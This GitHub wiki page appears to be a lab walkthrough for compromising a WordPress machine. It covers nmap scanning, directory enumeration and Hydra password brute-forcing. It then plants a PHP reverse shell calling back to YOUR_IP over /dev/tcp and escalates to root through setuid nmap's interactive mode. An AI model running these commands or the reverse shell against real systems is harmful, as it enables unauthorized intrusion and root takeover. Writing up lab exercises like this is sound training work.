Welcome to the CyberSecurity wiki!


A)Check for open ports and services using nmap
B)Try to find web page e.g. login.html login.php and if its wordpress it must be wp-login.php
C)Look out for some files using dirbuster e.g. robots.txt, readme.txt for any help
D)Now using hydra  / Burpsuite you should try to get username and password
E)Login to web i.e. http://<IPAddress>/wp-login.php
F) on one terminal start listener: nc -lvnp 4444
G) Method here we can use is 

     edit any php to execute below code so it works as reverse shell

    <?php
    exec("/bin/bash -c 'bash -i >& /dev/tcp/YOUR_IP/4444 0>&1'");**
    ?>

Now you will login as user who has started http process on target machine in our example its "daemon" as user


<img width="711" height="275" alt="image" src="https://github.com/user-attachments/assets/c5a712bc-aeb8-433a-b86a-fc37986eeafc" />

H) look out for setuid files using find command - find / -perm -u=s -type f 2>/dev/null

<img width="758" height="437" alt="image" src="https://github.com/user-attachments/assets/397cec5a-2650-4508-86c2-020cd73e5344" />
I) Start a new terminal 
    Type below commands on the prompt

    * nmap --interactive ( nmap version here is 3.18) vulnerable version !
    * !whoami
    * python -c 'import pty; pty.spawn("/bin/bash")' # This will convert your half shell to full shell
I) you are logged in as root now ! hurray